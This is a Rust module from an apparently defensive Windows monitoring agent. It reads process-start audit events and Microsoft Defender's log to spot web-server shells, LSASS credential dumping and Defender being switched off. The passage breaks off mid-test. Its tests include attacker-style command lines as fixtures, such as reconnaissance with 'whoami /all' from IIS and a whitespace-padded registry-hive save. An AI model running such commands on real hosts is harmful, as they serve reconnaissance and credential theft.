//! What only Windows tells (extended profile): programs that ended before the
//! agent looked, copies of the stored passwords, what a web server starts
//! without a shell, and what Microsoft Defender found or was told to do.
//!
//! The rules are pure functions over the events' text, and are tested on
//! every system. Only `events` asks Windows.

pub(super) mod commands;
#[cfg_attr(not(windows), allow(dead_code))]
mod defender;
#[cfg_attr(not(windows), allow(dead_code))]
mod events;
#[cfg_attr(not(windows), allow(dead_code))]
pub(in crate::detect) mod starts;

use super::extended::{self, same_program, today, without_numbers};
use super::procs::{self, norm_name, Captured};
use super::{rule_active, same_key, told_once};
use crate::config::Config;
use events::{Aside, Channel, Event, Read};
use serde::{Deserialize, Serialize};
use starts::Start;
use std::cell::RefCell;
use std::collections::{HashMap, HashSet};
use std::time::{Duration, Instant};
use tripvex_common::{Finding, ProcInfo, Severity};

/// What these rules remember, as part of the agent's state.
#[derive(Serialize, Deserialize, Default, Clone, Debug)]
#[serde(default)]
pub struct Memory {
    /// The first pass with these rules on is over.
    learned: bool,
    defender: defender::Seen,
    /// Did Windows write down program starts when it was last asked?
    records: Option<bool>,
    #[serde(skip)]
    pub(super) changed: bool,
}

impl Memory {
    /// Did Defender find something, and what became of it is not clear yet?
    pub fn waits(&self) -> bool {
        self.defender.waits()
    }
}

/// These rules know more with the starts from Windows' log.
const START_RULES: &[&str] = &[
    starts::SERVICE_RULE,
    starts::DUMP_RULE,
    "proc.lolbin",
    "proc.attack_tool",
];

/// So many starts are read in a pass.
const MOST_STARTS: usize = 2000;
/// A pass waits so long for what Windows is asked.
const WAIT: Duration = Duration::from_secs(2);
/// A look into the log that takes longer than this is not made at every pass.
const SLOW: Duration = Duration::from_millis(500);
const DEFENDER_EVERY: Duration = Duration::from_secs(30);
/// Defender's own updates start its service again.
const GONE_FOR: Duration = MINUTE;
const MINUTE: Duration = Duration::from_secs(60);

/// A process as the process list had it when it was judged.
struct Listed {
    start: u64,
    /// Its command line was known.
    complete: bool,
    seen: Instant,
}

#[cfg_attr(not(windows), allow(dead_code))]
pub struct Windows {
    on: bool,
    /// The agent itself, which is not judged.
    me: u32,
    last: Option<u64>,
    next_read: Option<Instant>,
    /// Looks in a row that did not get to the end.
    behind: u32,
    warned: Option<Instant>,
    /// When it was last seen that the log is still the same.
    checked: Option<Instant>,
    security: Aside<Result<Read, u32>>,
    listed: HashMap<u32, Listed>,
    /// The last start of each process number, to name parents that are gone.
    recent: HashMap<u32, (Instant, ProcInfo)>,
    /// Of the starts of this pass: do they have an administrator's rights?
    admins: HashMap<(u32, u64), Option<bool>>,
    policy: Aside<Option<bool>>,
    asked: Option<Instant>,
    records: Option<bool>,
    log: Aside<Result<Read, u32>>,
    next_defender: Option<Instant>,
    /// Looks in a row that Defender's log did not answer.
    unheard: u32,
    unheard_told: Option<Instant>,
    /// Defender's service was last seen then.
    protected: Option<Instant>,
}

/// Is one of the rules on that go by program starts?
pub fn wants_starts(cfg: &Config) -> bool {
    START_RULES.iter().any(|r| rule_active(cfg, r))
}

/// The folder of Windows, as the agent was told by whoever started it.
fn root() -> String {
    std::env::var("SystemRoot").unwrap_or_else(|_| "C:\\Windows".into())
}

fn due(at: Option<Instant>) -> bool {
    at.is_none_or(|t| Instant::now() >= t)
}

#[cfg_attr(not(windows), allow(dead_code))]
impl Windows {
    pub fn new(cfg: &Config) -> Windows {
        Windows {
            on: cfg!(windows) && wants_starts(cfg),
            me: std::process::id(),
            last: None,
            next_read: None,
            behind: 0,
            warned: None,
            checked: None,
            security: Aside::default(),
            listed: HashMap::new(),
            recent: HashMap::new(),
            admins: HashMap::new(),
            policy: Aside::default(),
            asked: None,
            records: None,
            log: Aside::default(),
            next_defender: None,
            unheard: 0,
            unheard_told: None,
            protected: None,
        }
    }

    // ------------------------------------------------------------- starts

    /// Program starts that Windows wrote down since the last pass. To be
    /// called before the processes are listed: what is not among those has
    /// ended.
    pub fn read_starts(&mut self) -> Vec<Event> {
        if !self.on || !due(self.next_read) {
            return Vec::new();
        }
        if self.asked.is_none_or(|t| t.elapsed() > 5 * MINUTE) {
            self.asked = Some(Instant::now());
            let policy = self.policy.ask("", WAIT, events::records_starts);
            self.records = policy.flatten();
        }
        if self.records == Some(false) {
            self.last = None;
            return Vec::new();
        }
        const SECURITY: [&str; 2] = ["Microsoft-Windows-Security-Auditing", "EventID=4688"];
        // (It may have been cleared, and counts from the beginning again.)
        let check = self.checked.is_none_or(|t| t.elapsed() > MINUTE);
        let last = self.last;
        let read = self.security.ask(&format!("{:?}", last), WAIT, move || {
            let mut log = Channel::new("Security", SECURITY[0], SECURITY[1]);
            events::look(&mut log, last, check, MOST_STARTS)
        });
        let Some(read) = read else {
            // It is still being read, which a later pass finds done. (Or
            // somebody holds the service: no look takes so long.)
            if self.security.waits() > MINUTE {
                self.behind = self.behind.max(2);
                self.looked(None);
            }
            return Vec::new();
        };
        if check {
            self.checked = Some(Instant::now());
        }
        self.looked(read.as_ref().ok());
        let Ok(read) = read else { return Vec::new() };
        self.last = Some(read.last);
        read.events
    }

    /// When to look into the log again, and what the operator has to know.
    /// `None`: it does not answer.
    fn looked(&mut self, read: Option<&Read>) {
        let nothing = read.is_none_or(|r| r.more && r.events.is_empty());
        let pause = match read {
            None => MINUTE,
            // (A tenth of the time at most goes into this.)
            Some(r) if r.took > SLOW && (nothing || !r.more) => r.took * 10,
            Some(_) => Duration::ZERO,
        };
        self.next_read = Some(Instant::now() + pause);
        self.behind = match read {
            Some(r) if !r.more => 0,
            _ => self.behind + 1,
        };
        if self.behind >= 3 && self.warned.is_none_or(|t| t.elapsed() > 60 * MINUTE) {
            self.warned = Some(Instant::now());
            crate::warn!("{}", match nothing {
                true => "Windows' Security log cannot be read, or takes too long: commands that end within a few seconds are not seen",
                false => "Windows records program starts faster than Tripvex reads them; they are looked at later, and some are lost if the Security log is overwritten first",
            });
        }
    }

    /// Those of the starts that have ended, with what is known of who started
    /// them. The others get what the process list does not say.
    pub fn ended(&mut self, all: &mut [ProcInfo], wrote: Vec<Event>) -> Vec<Captured> {
        self.admins.clear();
        if !self.on {
            return Vec::new();
        }
        let wrote: Vec<Start> = wrote.iter().filter_map(starts::start).collect();
        let ask = self.to_ask(all, &wrote);
        for p in all.iter_mut().filter(|p| ask.contains(&p.pid)) {
            procs::ask_kernel(p);
        }
        self.sort(all, wrote, self.me)
    }

    /// Whose command line is needed: that of what is new, and of what started
    /// it (`w3wp -ap "shop"` names the site). As for `starts::start`, not that
    /// of Java.
    fn to_ask(&self, all: &[ProcInfo], wrote: &[Start]) -> HashSet<u32> {
        let new = |p: &&ProcInfo| self.listed.get(&p.pid).is_none_or(|l| l.start != p.start);
        let new = all.iter().filter(new).flat_map(|p| [p.pid, p.ppid]);
        let mut ask: HashSet<u32> = new.chain(wrote.iter().map(|s| s.p.ppid)).collect();
        for p in all.iter().filter(|p| procs::is_java(&norm_name(&p.name))) {
            ask.remove(&p.pid);
        }
        ask
    }

    fn sort(&mut self, all: &mut [ProcInfo], wrote: Vec<Start>, me: u32) -> Vec<Captured> {
        let now = Instant::now();
        let at: HashMap<u32, usize> = all.iter().enumerate().map(|(i, p)| (p.pid, i)).collect();
        let mut out = Vec::new();
        for s in wrote {
            let mut p = s.p.clone();
            let running = at
                .get(&p.pid)
                .map(|i| &mut all[*i])
                .filter(|r| starts::same(r, &p));
            let listed = self.listed.get(&p.pid).filter(|l| {
                let start = ProcInfo {
                    start: l.start,
                    exe: String::new(),
                    ..p.clone()
                };
                l.start != 0 && starts::same(&start, &p)
            });
            if let Some(l) = listed {
                p.start = l.start;
            }
            // Judged as part of the process list, with all there is to know,
            // or about to be.
            let known = match (&running, listed) {
                (_, Some(l)) => l.complete || p.cmdline.is_empty(),
                (running, None) => running.is_some(),
            };
            if let Some(r) = running {
                p.start = r.start;
                if r.cmdline.is_empty() {
                    r.cmdline.clone_from(&p.cmdline);
                }
                r.user.clone_from(&p.user);
            }
            let ancestors = self.above(&p, &s.parent, all, &at);
            if self.recent.len() >= 4096 {
                self.recent
                    .retain(|_, (t, _)| now.duration_since(*t) < 10 * MINUTE);
                if self.recent.len() >= 4096 {
                    self.recent.clear();
                }
            }
            let short = ProcInfo {
                cmdline: crate::util::clip(&p.cmdline, 300),
                ..p.clone()
            };
            self.recent.insert(p.pid, (now, short));
            let mine = |p: &ProcInfo| p.pid == me || p.ppid == me;
            let own = mine(&p) || ancestors.iter().any(mine);
            if known || own {
                continue;
            }
            self.admins.insert((p.pid, p.start), s.admin);
            out.push(Captured {
                opened: false,
                p,
                ancestors,
                started_by: Vec::new(),
                program: None,
                socket: None,
                pipe: None,
                memory: Default::default(),
            });
        }
        out
    }

    /// Up to three parents. The name that Windows wrote down for the first
    /// wins over a number that somebody else may have by now.
    fn above(
        &self,
        p: &ProcInfo,
        parent: &str,
        all: &[ProcInfo],
        at: &HashMap<u32, usize>,
    ) -> Vec<ProcInfo> {
        let mut out: Vec<ProcInfo> = Vec::new();
        let (mut pid, mut time, mut exe) = (p.ppid, p.start, parent);
        while out.len() < 3 && pid != 0 && pid != p.pid {
            let is = |a: &&ProcInfo| {
                procs::before(a, time)
                    && (exe.is_empty() || a.exe.is_empty() || a.exe.eq_ignore_ascii_case(exe))
            };
            let running = at.get(&pid).map(|i| &all[*i]).filter(is);
            let Some(a) = running.or_else(|| self.recent.get(&pid).map(|(_, a)| a).filter(is))
            else {
                if !exe.is_empty() {
                    out.push(ProcInfo {
                        pid,
                        name: crate::util::basename(exe).into(),
                        exe: exe.into(),
                        ..Default::default()
                    });
                }
                break;
            };
            (pid, time, exe) = (a.ppid, a.start, "");
            out.push(a.clone());
        }
        out
    }

    /// Judge what has ended, and what is new in the process list. The rest of
    /// the process rules have seen the latter already.
    pub fn judge(
        &mut self,
        cfg: &Config,
        memory: &mut extended::Memory,
        ended: &[Captured],
        all: &[ProcInfo],
    ) -> Vec<Finding> {
        self.judge_asking(&procs::system_started, cfg, memory, ended, all)
    }

    fn judge_asking(
        &mut self,
        of_system: &dyn Fn(&ProcInfo) -> bool,
        cfg: &Config,
        memory: &mut extended::Memory,
        ended: &[Captured],
        all: &[ProcInfo],
    ) -> Vec<Finding> {
        if !self.on {
            return Vec::new();
        }
        let root = root();
        let is_lsass = |p: &&ProcInfo| {
            norm_name(&p.name) == "lsass"
                && (p.exe.is_empty()
                    || p.exe
                        .eq_ignore_ascii_case(&format!("{}\\System32\\lsass.exe", root)))
        };
        let host = Host {
            root: &root,
            lsass: all.iter().find(is_lsass).map(|p| p.pid),
            of_system: &once_each(of_system),
        };
        let me = self.me;
        let mut out = Vec::new();
        for c in ended {
            let mut found = procs::evaluate_ended(c, cfg, host.of_system);
            let above: Vec<&ProcInfo> = c.ancestors.iter().collect();
            let admin = || self.admins.get(&(c.p.pid, c.p.start)).copied().flatten();
            found.extend(host.judge(&c.p, &above, cfg, &admin));
            let seen = self
                .listed
                .get(&c.p.pid)
                .is_some_and(|l| l.start == c.p.start);
            out.extend(found.into_iter().map(|f| from_the_log(f, c, seen)));
        }
        let by_pid: HashMap<u32, &ProcInfo> = all.iter().map(|p| (p.pid, p)).collect();
        for p in all {
            if self.listed.get(&p.pid).is_some_and(|l| l.start == p.start) {
                continue;
            }
            let mut above: Vec<&ProcInfo> = Vec::new();
            let mut child = p;
            while let Some(a) = by_pid
                .get(&child.ppid)
                .filter(|a| a.pid != 0 && above.len() < 3)
            {
                if a.pid == p.pid || !procs::before(a, child.start) {
                    break;
                }
                above.push(a);
                child = a;
            }
            if p.pid == me || above.iter().any(|a| a.pid == me) {
                continue;
            }
            out.extend(host.judge(p, &above, cfg, &|| procs::elevated(p.pid)));
        }
        self.note(all);
        let windows = memory.of_windows().0;
        let learn = !std::mem::replace(&mut windows.learned, true);
        windows.changed |= learn;
        if learn {
            // What was there before these rules is no news.
            out.retain(|f| f.rule != starts::SERVICE_RULE || memory.tell(f, true));
            let new = out.iter_mut().filter(|f| f.rule == starts::DUMP_RULE);
            new.for_each(|f| f.severity = f.severity.min(Severity::Medium));
        }
        out.into_iter().map(extended::tidy).collect()
    }

    fn note(&mut self, all: &[ProcInfo]) {
        let now = Instant::now();
        for p in all {
            let new = Listed {
                start: p.start,
                complete: !p.cmdline.is_empty(),
                seen: now,
            };
            match self.listed.get_mut(&p.pid) {
                // (Its command line is read once.)
                Some(l) if l.start == p.start => l.seen = now,
                _ => {
                    self.listed.insert(p.pid, new);
                }
            }
        }
        // (Windows' record of a start can be read some minutes later.)
        self.listed
            .retain(|_, l| now.duration_since(l.seen) < 10 * MINUTE);
    }

    // ----------------------------------------------------------- Defender

    /// What Defender found, and whether it and Windows' own record of starts
    /// are still on.
    pub fn defender(
        &mut self,
        cfg: &Config,
        memory: &mut extended::Memory,
        all: &[ProcInfo],
    ) -> Vec<Finding> {
        let on = |r: &str| rule_active(cfg, r);
        let (found, off) = (on(defender::FOUND_RULE), on(defender::OFF_RULE));
        let mut out = Vec::new();
        if !found {
            memory.of_windows().0.defender.forget();
        }
        if !cfg!(windows) || !found && !off {
            return out;
        }
        if off {
            out.extend(self.still_on(memory, all, Instant::now(), today()));
        }
        if !due(self.next_defender) {
            return out;
        }
        let last = memory.of_windows().0.defender.last;
        let read = self.log.ask(&format!("{:?}", last), WAIT, move || {
            let mut log = Channel::new(defender::LOG, defender::PROVIDER, defender::IDS);
            events::look(&mut log, last, true, 500)
        });
        let none = matches!(read, Some(Err(events::NO_LOG)));
        self.heard(read.as_ref().is_some_and(|r| r.is_ok()) || none);
        // (It does not exist everywhere: seldom asked for then.)
        let often = if none { 20 } else { 1 };
        self.next_defender = Some(Instant::now() + often * DEFENDER_EVERY);
        let (mut events, last) = match read {
            Some(Ok(read)) => (read.events, Some(read.last)),
            _ => (Vec::new(), last),
        };
        events.retain(|e| if e.id < 5000 { found } else { off });
        let (windows, told, daily) = memory.of_windows();
        windows.changed |= windows.defender.last != last || windows.waits();
        windows.defender.last = last;
        let today = today();
        let tell = defender::Tell {
            told,
            room: &mut |rule, severity, user| daily.room(rule, severity, user, today),
            today,
        };
        out.extend(windows.defender.judge(&events, tell));
        out
    }

    /// Did Defender's log answer?
    fn heard(&mut self, answer: bool) {
        self.unheard = if answer { 0 } else { self.unheard + 1 };
        let told = self.unheard_told;
        if self.unheard >= 3 && told.is_none_or(|t| t.elapsed() > 60 * MINUTE) {
            self.unheard_told = Some(Instant::now());
            crate::warn!("Microsoft Defender's log cannot be read, or takes too long: what Defender finds, and that it is switched off, is not reported until it can");
        }
    }

    fn still_on(
        &mut self,
        memory: &mut extended::Memory,
        all: &[ProcInfo],
        now: Instant,
        today: u64,
    ) -> Vec<Finding> {
        let mut out = Vec::new();
        let memory = memory.of_windows().0;
        let since = tripvex_common::now();
        if all.iter().any(is_defender) {
            self.protected = Some(now);
            memory.defender.is_on("service");
        } else if self
            .protected
            .is_some_and(|t| now.duration_since(t) >= GONE_FOR)
        {
            self.protected = None;
            memory.changed = true;
            // (Another product was installed: its log has said that it is off.)
            let told = memory.defender.is_off("real-time");
            if memory.defender.goes_off("service", today) && !told {
                out.push(defender::off(
                    "Microsoft Defender",
                    "service",
                    "its service is gone",
                    since,
                ));
            }
        }
        if self.records.is_some() && self.records != memory.records {
            let stopped = memory.records == Some(true);
            memory.records = self.records;
            memory.changed = true;
            if !stopped {
                memory.defender.is_on("records");
            } else if memory.defender.goes_off("records", today) {
                let mut f = defender::off(
                    "Windows' security log",
                    "records",
                    "Windows no longer records which programs are started",
                    since,
                );
                f.title = "Windows no longer records which programs are started".into();
                f.detail = "The audit policy for program starts was on, and is off now. Programs that end within a few seconds are not seen any more. Intruders do this before they go on. An administrator or a group policy may have done it as well.".into();
                out.push(f);
            }
        }
        out
    }
}

/// Asks once for each process: a service can start hundreds of programs in a
/// pass, and the answer can take a list of all processes.
fn once_each(ask: impl Fn(&ProcInfo) -> bool) -> impl Fn(&ProcInfo) -> bool {
    let known = RefCell::new(HashMap::new());
    move |p| {
        let mut known = known.borrow_mut();
        *known.entry((p.pid, p.start)).or_insert_with(|| ask(p))
    }
}

/// Its service, where only administrators can put it.
fn is_defender(p: &ProcInfo) -> bool {
    let e = p.exe.to_ascii_lowercase();
    let below = |d: &str| e.get(1..).is_some_and(|e| e.starts_with(d));
    e.ends_with("\\msmpeng.exe")
        && (below(":\\programdata\\microsoft\\windows defender\\")
            || below(":\\program files\\windows defender\\"))
}

/// What the rules need to know of this host.
struct Host<'a> {
    /// The folder of Windows.
    root: &'a str,
    /// The process id of LSASS.
    lsass: Option<u32>,
    /// Did the system start this service?
    of_system: &'a dyn Fn(&ProcInfo) -> bool,
}

impl Host<'_> {
    /// The rules for Windows alone, for one start. `admin`: does it have an
    /// administrator's rights? (Asked only if it matters.)
    fn judge(
        &self,
        p: &ProcInfo,
        above: &[&ProcInfo],
        cfg: &Config,
        admin: &dyn Fn() -> Option<bool>,
    ) -> Vec<Finding> {
        if procs::allowed(p, cfg) {
            return Vec::new();
        }
        let parent = above.first().copied();
        let service =
            parent.and_then(|s| starts::service_program(p, s, cfg, self.root, self.of_system));
        // (Fetched and run at once is worse, and was told.)
        let saved = || {
            procs::lolbin(&norm_name(&p.name), &p.cmdline)
                .is_none()
                .then(|| starts::saved(p))
                .flatten()
        };
        [service, starts::dump(p, parent, self.lsass, admin), saved()]
            .into_iter()
            .flatten()
            .collect()
    }
}

const RECORD: &str = "Windows' record of program starts (event 4688)";

/// A finding about a program that is gone. `seen`: the process list had it as
/// well, without its command line.
fn from_the_log(mut f: Finding, c: &Captured, seen: bool) -> Finding {
    // Known only from a text: that must not cut a host off at critical.
    f.severity = f.severity.min(Severity::High);
    if !told_once(&f) && !seen {
        // (A job that a site runs every hour, or a loop.)
        let parent = c.ancestors.first().map_or("", |a| a.exe.as_str());
        let key = same_key(&[
            &same_program(parent),
            &same_program(&c.p.exe),
            &without_numbers(&c.p.cmdline),
            f.severity.as_str(),
        ]);
        f = f.key(key);
    }
    f.detail.push_str(if seen {
        " Its command line is known only from Windows' own record."
    } else {
        " It had ended before the agent looked, so this is known only from Windows' own record."
    });
    f.ev("seen_in", RECORD)
}

/// The same for what the rules about arguments found: they get these starts
/// together with those of the process list.
#[cfg_attr(target_os = "linux", allow(dead_code))]
pub fn say_where_from(found: &mut [Finding], ended: &[Captured]) {
    let of_the_log = |f: &Finding| {
        let pid = f.evidence.get("pid").and_then(|p| p.parse().ok());
        pid.is_some_and(|pid: u32| ended.iter().any(|c| c.p.pid == pid))
    };
    for f in found.iter_mut().filter(|f| of_the_log(f)) {
        f.detail
            .push_str(" This is known only from Windows' own record.");
        f.evidence.insert("seen_in".into(), RECORD.into());
    }
}

// --------------------------------------------------------- for the operator

/// What `tripvex-agent check` says about the record of program starts, and with
/// `short` the log when the agent starts.
pub fn told_by_check(cfg: &Config, short: bool) -> Vec<String> {
    if !cfg!(windows) || short && !wants_starts(cfg) {
        return Vec::new();
    }
    let key = "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\Audit";
    let value = "ProcessCreationIncludeCmdLine_Enabled";
    let with = crate::util::cmd_stdout("reg", &["query", key, "/v", value]);
    let mut out = recording(
        events::records_starts(),
        with.is_some_and(|o| o.contains("0x1")),
    );
    if short && out.len() > 1 {
        out.truncate(1);
        out[0].push_str(" (`tripvex-agent check` says how to change that)");
    } else if !wants_starts(cfg) {
        out.push("  (Only the extended profile uses them.)".into());
    }
    out
}

fn recording(starts: Option<bool>, with_commands: bool) -> Vec<String> {
    const COMMANDS: &str = "    reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\Audit /v ProcessCreationIncludeCmdLine_Enabled /t REG_DWORD /d 1 /f";
    const PASSWORDS: &str =
        "  Whoever can read the Security log can then read command lines, also passwords in them.";
    let lines: &[&str] = match (starts, with_commands) {
        (Some(true), true) => &["program starts: Windows records them, with command lines"],
        (Some(true), false) => &[
            "program starts: Windows records them, but without command lines.",
            "  To change that, in an administrator's prompt:",
            COMMANDS,
            PASSWORDS,
        ],
        (Some(false), _) => &[
            "program starts: Windows does not record them, so commands that end within a few seconds are not seen.",
            "  To change that, in an administrator's prompt:",
            "    auditpol /set \"/subcategory:{0CCE922B-69AE-11D9-BED3-505054503030}\" /success:enable",
            COMMANDS,
            "    wevtutil sl Security /ms:134217728",
            "  The last line gives the log room (128 MB): the commands of Tripvex alone fill about 100 MB a day. A larger one takes longer to search for logins, at every pass.",
            PASSWORDS,
            "  In a domain, set both in Group Policy: a local setting is overwritten there.",
        ],
        (None, _) => &["program starts: could not find out whether Windows records them"],
    };
    lines.iter().map(|l| l.to_string()).collect()
}

#[cfg(test)]
mod tests {
    use super::events::tests::xml;
    use super::*;
    use crate::config::Profile;

    const NOON: u64 = 1_798_718_400_000;
    const WINDIR: &str = r"C:\Windows";
    const W3WP: &str = r"C:\Windows\System32\inetsrv\w3wp.exe";

    fn extended() -> Config {
        let mut cfg = Config::default();
        cfg.detect.profile = Profile::Extended;
        cfg
    }

    fn windows() -> Windows {
        let mut w = Windows::new(&extended());
        w.on = true;
        // (The tests can be run as one of the processes they make up.)
        w.me = u32::MAX;
        w
    }

    fn proc(pid: u32, ppid: u32, exe: &str, cmdline: &str, start: u64) -> ProcInfo {
        ProcInfo {
            pid,
            ppid,
            name: crate::util::basename(exe).into(),
            exe: exe.into(),
            cmdline: cmdline.into(),
            start,
            ..Default::default()
        }
    }

    /// The start of a process, some seconds after noon: one of a site for what
    /// IIS starts, and SYSTEM's otherwise.
    fn wrote(pid: u32, ppid: u32, exe: &str, cmdline: &str, parent: &str, secs: u32) -> Event {
        let time = format!("2026-12-31T12:00:{:02}.0010000Z", secs);
        let (pid, ppid) = (format!("{:#x}", pid), format!("{:#x}", ppid));
        let sid = if parent == W3WP {
            "S-1-5-82-1"
        } else {
            "S-1-5-18"
        };
        let e = xml(
            "Microsoft-Windows-Security-Auditing",
            4688,
            1000 + u64::from(secs),
            &time,
            &[
                ("SubjectUserSid", sid),
                ("SubjectUserName", "shop"),
                ("SubjectDomainName", "IIS APPPOOL"),
                ("NewProcessId", &pid),
                ("NewProcessName", exe),
                ("ProcessId", &ppid),
                ("CommandLine", cmdline),
                ("TargetUserSid", "S-1-0-0"),
                ("TargetUserName", "-"),
                ("TargetDomainName", "-"),
                ("ParentProcessName", parent),
                ("MandatoryLabel", "S-1-16-12288"),
            ],
        );
        events::event(&e).unwrap()
    }

    fn sorted(w: &mut Windows, all: &mut [ProcInfo], events: &[Event]) -> Vec<Captured> {
        let starts = events.iter().filter_map(starts::start).collect();
        w.sort(all, starts, 4)
    }

    fn rules(f: &[Finding]) -> Vec<(&str, Severity)> {
        f.iter().map(|f| (f.rule.as_str(), f.severity)).collect()
    }

    /// What the engine makes of it.
    fn told(cfg: &Config, memory: &mut extended::Memory, found: Vec<Finding>) -> Vec<Finding> {
        let new = found.into_iter().filter(|f| rule_active(cfg, &f.rule));
        new.filter(|f| !told_once(f) || memory.tell(f, false))
            .collect()
    }

    #[test]
    fn the_default_profile_reads_nothing() {
        let mut cfg = Config::default();
        assert!(!wants_starts(&cfg) && !Windows::new(&cfg).on);
        let mut w = Windows::new(&cfg);
        assert!(w.read_starts().is_empty() && w.ended(&mut [], Vec::new()).is_empty());
        let one = Config::parse("[rules.\"cred.dump\"]\nenabled = true").unwrap();
        assert!(wants_starts(&one) && wants_starts(&extended()));
        assert_eq!(Windows::new(&one).on, cfg!(windows));
        cfg.rules = one.rules;
        assert!(wants_starts(&cfg));
        for r in [
            starts::SERVICE_RULE,
            starts::DUMP_RULE,
            defender::FOUND_RULE,
            defender::OFF_RULE,
        ] {
            assert!(!super::super::HIGH_CERTAINTY.contains(&r));
        }
    }

    #[test]
    fn a_log_that_answers_slowly_is_asked_seldom() {
        let mut w = windows();
        let mut looked = |read: Option<(usize, bool, u64)>| {
            let read = read.map(|(n, more, took)| Read {
                events: vec![Event::default(); n],
                more,
                took: Duration::from_millis(took),
                ..Read::default()
            });
            let now = Instant::now();
            w.looked(read.as_ref());
            let pause = w.next_read.unwrap().duration_since(now).as_secs();
            (pause, w.behind, w.warned.is_some())
        };
        assert_eq!(looked(Some((9, false, 20))), (0, 0, false));
        assert_eq!(looked(Some((9, false, 3000))), (30, 0, false));
        // There is more: at once, however long it takes.
        assert_eq!(looked(Some((2000, true, 3000))), (0, 1, false));
        // It took all the time there is, and brought nothing.
        assert_eq!(looked(Some((0, true, 30_000))), (300, 2, false));
        assert_eq!(looked(None), (60, 3, true));
    }

    #[test]
    fn a_start_as_windows_writes_it() {
        let e = wrote(
            0x1a2c,
            0x9c4,
            r"C:\Windows\System32\whoami.exe",
            "whoami  /all",
            W3WP,
            0,
        );
        let s = starts::start(&e).unwrap();
        assert_eq!((s.p.pid, s.p.ppid, s.p.start), (6700, 2500, NOON + 1));
        assert_eq!(
            (s.p.name.as_str(), s.p.cmdline.as_str()),
            ("whoami.exe", "whoami  /all")
        );
        assert_eq!(
            (s.p.user.as_str(), s.parent.as_str()),
            (r"IIS APPPOOL\shop", W3WP)
        );
        assert_eq!(s.admin, Some(false), "at that level, but no administrator");
        let of =
            |cmdline: &str, exe: &str| starts::start(&wrote(9, 4, exe, cmdline, "", 0)).unwrap();
        // White space does not push anything out of sight.
        let s = of(&format!("reg {} save", " ".repeat(20_000)), r"C:\x\reg.exe");
        assert!(s.p.cmdline.ends_with(" save") && s.admin == Some(true));
        assert_eq!(of("java -jar a.jar", r"C:\x\java.exe").p.cmdline, "");
        // Windows 7: neither the command line nor the parent's name.
        let old = xml(
            "P",
            4688,
            1,
            "2026-12-31T12:00:00Z",
            &[
                ("SubjectUserSid", "S-1-5-18"),
                ("SubjectUserName", "HOST$"),
                ("NewProcessId", "0x10"),
                ("NewProcessName", r"C:\x.exe"),
                ("ProcessId", "0x4"),
            ],
        );
        let s = starts::start(&events::event(&old).unwrap()).unwrap();
        assert_eq!(
            (s.p.user.as_str(), s.parent.as_str(), s.admin),
            ("SYSTEM", "", Some(true))
        );
        let other = old.replace("S-1-5-18</Data>", "S-1-5-21-1-1001</Data>");
        assert_eq!(
            starts::start(&events::event(&other).unwrap())
                .unwrap()
                .admin,
            None
        );
        let none = old.replace("0x10", "?");
        assert!(starts::start(&events::event(&none).unwrap()).is_none());
    }

    #[test]
    fn only_what_has_ended_is_judged_from_the_log() {
        let mut w = windows();
        let iis = proc(2500, 700, W3WP, "w3wp.exe -ap shop", NOON - 9000);
        let who = r"C:\Windows\System32\whoami.exe";
        let ping = r"C:\Windows\System32\ping.exe";
        let mut all = vec![iis.clone(), proc(31, 2500, ping, "", NOON + 2000)];
        let ended = sorted(
            &mut w,
            &mut all,
            &[
                wrote(30, 2500, who, "whoami /all", W3WP, 1),
                wrote(31, 2500, ping, "ping -t 192.0.2.1", W3WP, 2),
                // The agent's own, and what those start.
                wrote(32, 4, who, "whoami", "", 3),
                wrote(33, 32, who, "whoami", "", 3),
            ],
        );
        assert_eq!(ended.len(), 1);
        assert_eq!((ended[0].p.pid, ended[0].ancestors[0].pid), (30, 2500));
        assert_eq!(all[1].cmdline, "ping -t 192.0.2.1", "runs: only filled in");
        assert_eq!(all[1].user, r"IIS APPPOOL\shop");
        // The list had it, and it was judged.
        w.note(&all);
        let again = |w: &mut Windows| {
            sorted(
                w,
                &mut [iis.clone()],
                &[wrote(31, 2500, ping, "ping -t 192.0.2.1", W3WP, 2)],
            )
        };
        assert!(again(&mut w).is_empty());
        // The list had it without its command line, and it is gone.
        w.listed.get_mut(&31).unwrap().complete = false;
        let late = again(&mut w);
        assert_eq!((late.len(), late[0].p.start), (1, NOON + 2000));
        // Its number was given to another at once.
        let mut w = windows();
        let mut all = vec![proc(40, 2500, ping, "", NOON + 5500)];
        let two = [wrote(40, 2500, who, "whoami", W3WP, 5)];
        assert_eq!(sorted(&mut w, &mut all, &two)[0].p.exe, who);
    }

    /// Tomcat's own scripts would be shells of a web server, but only where
    /// they run at the moment when it starts itself.
    #[test]
    fn java_is_no_web_server_by_its_arguments() {
        let java = r"C:\help\jre\bin\java.exe";
        let args = "java -cp x org.apache.catalina.startup.Bootstrap start";
        let cmd = r"C:\Windows\System32\cmd.exe";
        let mut w = windows();
        let mut all = vec![proc(40, 700, java, "", NOON + 1000)];
        let both = [
            wrote(40, 700, java, args, "", 1),
            wrote(41, 40, cmd, "cmd /c ver", java, 1),
        ];
        let ended = sorted(&mut w, &mut all, &both);
        assert_eq!((ended.len(), all[0].cmdline.as_str()), (1, ""));
        let mut memory = extended::Memory::default();
        assert!(w
            .judge_asking(&|_| true, &extended(), &mut memory, &ended, &all)
            .is_empty());
    }

    #[test]
    fn whose_command_lines_are_read() {
        let mut w = windows();
        let mut all = vec![
            proc(700, 1, r"C:\Windows\System32\services.exe", "", 1),
            proc(2500, 700, W3WP, "", 2),
            proc(40, 700, r"C:\x\java.exe", "", 3),
        ];
        assert_eq!(w.to_ask(&all, &[]), HashSet::from([1, 700, 2500]));
        w.note(&all);
        assert!(w.to_ask(&all, &[]).is_empty(), "once");
        all.push(proc(41, 2500, r"C:\x\a.exe", "", 4));
        assert_eq!(w.to_ask(&all, &[]), HashSet::from([41, 2500]));
        w.note(&all);
        let ended = starts::start(&wrote(42, 2500, "a.exe", "", W3WP, 1)).unwrap();
        assert_eq!(w.to_ask(&all, &[ended]), HashSet::from([2500]));
    }

    #[test]
    fn who_started_what_has_ended() {
        let mut w = windows();
        let (cmd, who) = (
            r"C:\Windows\System32\cmd.exe",
            r"C:\Windows\System32\whoami.exe",
        );
        let names = |c: &Captured| {
            c.ancestors
                .iter()
                .map(|a| a.name.clone())
                .collect::<Vec<_>>()
        };
        // The parent ended too: from the log.
        let mut all = vec![proc(2500, 700, W3WP, "", NOON - 9000)];
        let ended = sorted(
            &mut w,
            &mut all,
            &[
